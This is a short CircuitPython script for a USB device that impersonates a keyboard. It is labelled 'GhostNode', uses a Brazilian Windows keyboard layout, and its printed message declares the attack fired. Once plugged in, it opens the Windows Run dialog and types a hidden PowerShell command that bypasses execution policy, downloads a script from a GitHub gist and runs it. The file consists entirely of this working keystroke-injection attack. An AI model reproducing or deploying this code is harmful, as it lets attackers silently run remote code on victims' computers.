import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
import adafruit_hid.keyboard_layout_win_br as layout_br

kbd = Keyboard(usb_hid.devices)
layout = layout_br.KeyboardLayout(kbd)

url_raw = "https://gist.githubusercontent.com/alexandrealvees/104ad3d7dbb1162734c68a96276027bf/raw/"

time.sleep(3) 

kbd.press(Keycode.GUI, Keycode.R)
kbd.release_all()
time.sleep(1) 

cmd = f"powershell -NoP -NonI -W Hidden -Exec Bypass -c \"IEX (New-Object Net.WebClient).DownloadString('{url_raw}')\""

layout.write(cmd)
time.sleep(0.5)
kbd.send(Keycode.ENTER)

print("GhostNode: Ataque disparado!")